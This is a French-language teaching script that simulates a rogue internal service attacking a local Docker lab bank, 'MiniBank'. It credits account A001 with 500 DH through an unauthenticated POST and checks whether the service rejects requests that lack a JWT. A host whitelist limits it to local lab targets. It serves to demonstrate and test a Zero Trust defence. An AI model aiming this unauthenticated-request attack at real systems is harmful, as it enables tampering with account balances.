"""Simulation d'un service tiers malveillant sur le réseau Docker MiniBank.

But pédagogique : montrer qu'un service qui peut joindre ACCOUNTS peut modifier
un solde si ACCOUNTS ne vérifie pas l'identité de l'appelant.

  - Version vulnérable : l'attaque RÉUSSIT (A001 : 1000 DH -> 1500 DH).
  - Version sécurisée  : la MÊME attaque, sans JWT, est refusée (HTTP 401).

GARDE-FOU : ce script refuse de viser autre chose que l'environnement MiniBank
local (hôtes autorisés ci-dessous). Il ne doit jamais être utilisé contre un
système externe.
"""
import os
import sys
from urllib.parse import urlparse

import httpx

HOTES_AUTORISES = {"accounts", "localhost", "127.0.0.1"}
CIBLE = os.environ.get("TARGET_URL", "http://accounts:8000").rstrip("/")
COMPTE = "A001"
MONTANT = 500


def cible_autorisee(url: str) -> bool:
    """N'autorise que les hôtes de l'environnement MiniBank local."""
    return urlparse(url).hostname in HOTES_AUTORISES


def lire_solde(http: httpx.Client) -> tuple[int, float | None]:
    """Lit le solde de A001 SANS jeton. Retourne (code HTTP, solde ou None)."""
    r = http.get(f"/accounts/{COMPTE}")
    solde = r.json().get("balance") if r.status_code == 200 else None
    return r.status_code, solde


def main() -> int:
    if not cible_autorisee(CIBLE):
        print(f"REFUS : la cible {CIBLE!r} n'est pas un hôte MiniBank local "
              f"({', '.join(sorted(HOTES_AUTORISES))}).")
        return 2

    print("=== MiniBank — Simulation d'attaque (service tiers non autorisé) ===")
    print(f"Cible : {CIBLE}   |   Compte visé : {COMPTE}   |   Aucun JWT envoyé\n")

    try:
        with httpx.Client(base_url=CIBLE, timeout=5) as http:
            code, avant = lire_solde(http)
            print(f"[1/4] Lecture du solde de {COMPTE}")
            print(f"      HTTP {code}  ->  solde = "
                  f"{f'{avant:.2f} DH' if avant is not None else 'illisible (accès refusé)'}")

            print(f"[2/4] Tentative : crédit de +{MONTANT} DH sur {COMPTE} (sans authentification)")
            r = http.post(f"/accounts/{COMPTE}/credit", json={"amount": MONTANT})

            print(f"[3/4] Code HTTP reçu : {r.status_code}")
            if r.status_code != 200:
                print(f"      Réponse : {r.text}")

            code_apres, apres = lire_solde(http)
            print(f"[4/4] Solde de {COMPTE} après l'opération")
            print(f"      HTTP {code_apres}  ->  solde = "
                  f"{f'{apres:.2f} DH' if apres is not None else 'illisible (accès refusé)'}")
    except httpx.HTTPError as exc:
        print(f"Cible injoignable ({type(exc).__name__}). Les conteneurs sont-ils démarrés ?")
        return 1

    print()
    if r.status_code == 200:
        print("VERDICT : ATTAQUE RÉUSSIE — ACCOUNTS a accepté une requête non authentifiée.")
    elif r.status_code in (401, 403):
        print("VERDICT : ATTAQUE BLOQUÉE — ACCOUNTS exige une identité vérifiable (Zero Trust).")
    else:
        print(f"VERDICT : résultat inattendu (HTTP {r.status_code}).")
    return 0


if __name__ == "__main__":
    sys.exit(main())
